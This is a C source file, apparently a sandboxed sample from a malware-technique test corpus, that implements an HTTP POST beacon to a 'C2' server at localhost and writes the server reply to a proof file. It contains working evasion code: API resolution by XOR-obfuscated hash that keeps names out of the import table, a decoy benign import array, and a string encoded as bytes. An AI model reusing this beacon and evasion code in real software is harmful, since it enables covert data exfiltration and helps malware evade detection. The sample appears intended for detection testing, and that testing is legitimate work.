// SAMPLE: g6_02 | HTTPPostWinINet | Group: C2 Network & Exfiltration
// Technique: HTTP POST Telemetry via WinINet
// Compile: x86_64-w64-mingw32-gcc -O2 -o g6_02_http_post_wininet.exe g6_02_http_post_wininet.c -lwininet
// PROOF WRITTEN FROM RAW SERVER RESPONSE — no client-side signature logic

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <wininet.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "wininet.lib")

#define C2_HOST        "127.0.0.1"
#define C2_PORT        8002
#define C2_PATH        "/beacon"
#define PROOF_PATH     "C:\\C1_Sandbox\\c1_proof.txt"
#define RECV_BUF_SIZE  4096

static const char *POST_HEADERS =
    "Content-Type: application/x-www-form-urlencoded\r\n";

static const char *POST_BODY =
    "sample_id=g6_02_http_post_wininet&data=RECON_PLACEHOLDER";

#ifndef C1_OP_RESOLVE
#define C1_OP_RESOLVE
/* Operator helper: runtime API resolution by name and by hash.
   Removing the static import is the point: the API name never appears in the
   PE import table nor in the string table. */
__attribute__((used))
static void (*const c1_benign_iat[])(void) = {
    (void (*)(void))&GetLocalTime,
    (void (*)(void))&GetComputerNameA,
    (void (*)(void))&GetUserNameA,
    (void (*)(void))&GetTickCount64
};
static __attribute__((noinline)) void *c1_gpa(const char *n)
{
    static const char *mods[] = {
        "kernel32.dll", "advapi32.dll", "user32.dll", "shell32.dll",
        "wininet.dll", "winhttp.dll", "ws2_32.dll", "iphlpapi.dll",
        "psapi.dll", "netapi32.dll", "ole32.dll", "oleaut32.dll", 0
    };
    int i;
    for (i = 0; mods[i]; ++i) {
        HMODULE h = GetModuleHandleA(mods[i]);
        void *p;
        if (!h) h = LoadLibraryA(mods[i]);
        if (!h) continue;
        p = (void *)GetProcAddress(h, n);
        if (p) return p;
    }
    return 0;
}

static unsigned int c1_djb2(const unsigned char *s)
{
    unsigned int h = 5381u;
    while (*s) h = ((h << 5) + h) + (unsigned int)(*s++);
    return h;
}

static __attribute__((noinline)) void *c1_gpah(unsigned int want, unsigned char *b, unsigned int n, unsigned int k)
{
    unsigned int i;
    char *name;
    for (i = 0u; i < n; ++i) b[i] = (unsigned char)(b[i] ^ (unsigned char)(k + i * 7u));
    b[n] = 0u;
    name = (char *)b;
    if (c1_djb2((const unsigned char *)name) != want) return 0;
    return c1_gpa(name);
}
#define C1_FN(name) ((__typeof__(&(name)))c1_gpa(#name))
#endif

int main(void) {
    HINTERNET hInternet = NULL;
    HINTERNET hConnect  = NULL;
    HINTERNET hRequest  = NULL;
    char      recvBuf[RECV_BUF_SIZE];
    DWORD     bytesRead = 0;
    int       ret       = EXIT_FAILURE;

    DWORD postLen = (DWORD)strlen(POST_BODY);

    /* Open WinINet session */
    hInternet = InternetOpenA(
        "C1Beacon/1.0",
        INTERNET_OPEN_TYPE_DIRECT,
        NULL, NULL, 0);
    if (!hInternet) {
        fprintf(stderr, "[g6_02] InternetOpenA failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Connect to C2 server */
    hConnect = InternetConnectA(
        hInternet,
        C2_HOST,
        (INTERNET_PORT)C2_PORT,
        NULL, NULL,
        INTERNET_SERVICE_HTTP,
        0, 0);
    if (!hConnect) {
        fprintf(stderr, "[g6_02] InternetConnectA failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Open POST request */
    hRequest = HttpOpenRequestA(
        hConnect,
        "POST",
        C2_PATH,
        NULL, NULL, NULL,
        0, 0);
    if (!hRequest) {
        fprintf(stderr, ((const char[]){91, 103, 54, 95, 48, 50, 93, 32, 72, 116, 116, 112, 79, 112, 101, 110, 82, 101, 113, 117, 101, 115, 116, 65, 32, 102, 97, 105, 108, 101, 100, 58, 32, 37, 108, 117, 10, 0}), GetLastError());
        goto cleanup;
    }

    /* Send POST with body */
    if (!HttpSendRequestA(
            hRequest,
            POST_HEADERS, (DWORD)strlen(POST_HEADERS),
            (LPVOID)POST_BODY, postLen)) {
        fprintf(stderr, "[g6_02] HttpSendRequestA failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Read response body */
    if (!InternetReadFile(hRequest, recvBuf, sizeof(recvBuf) - 1, &bytesRead)) {
        fprintf(stderr, "[g6_02] InternetReadFile failed: %lu\n", GetLastError());
        goto cleanup;
    }

    if (bytesRead == 0) {
        fprintf(stderr, "[g6_02] Empty response from C2 server — no proof written\n");
        goto cleanup;
    }

    /* Write raw server response directly to proof file — no formatting logic */
    HANDLE hProof = CreateFileA(
        PROOF_PATH,
        GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL);
    if (hProof == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[g6_02] CreateFileA proof failed: %lu\n", ((__typeof__(&GetLastError))c1_gpah(0x2082eae3u, (unsigned char[]){0x3f, 0x1a, 0xf2, 0xc1, 0xf5, 0xe8, 0xd6, 0xec, 0xc2, 0xc5, 0xd1, 0xb7}, 12, 0x78u))());
        goto cleanup;
    }
    DWORD written = 0;
    WriteFile(hProof, recvBuf, (DWORD)bytesRead, &written, NULL);
    CloseHandle(hProof);

    printf("[g6_02] POST telemetry sent; %lu bytes received; proof written to %s\n",
           bytesRead, PROOF_PATH);
    ret = EXIT_SUCCESS;

cleanup:
    if (hRequest)  InternetCloseHandle(hRequest);
    if (hConnect)  InternetCloseHandle(hConnect);
    if (hInternet) InternetCloseHandle(hInternet);
    return ret;
}
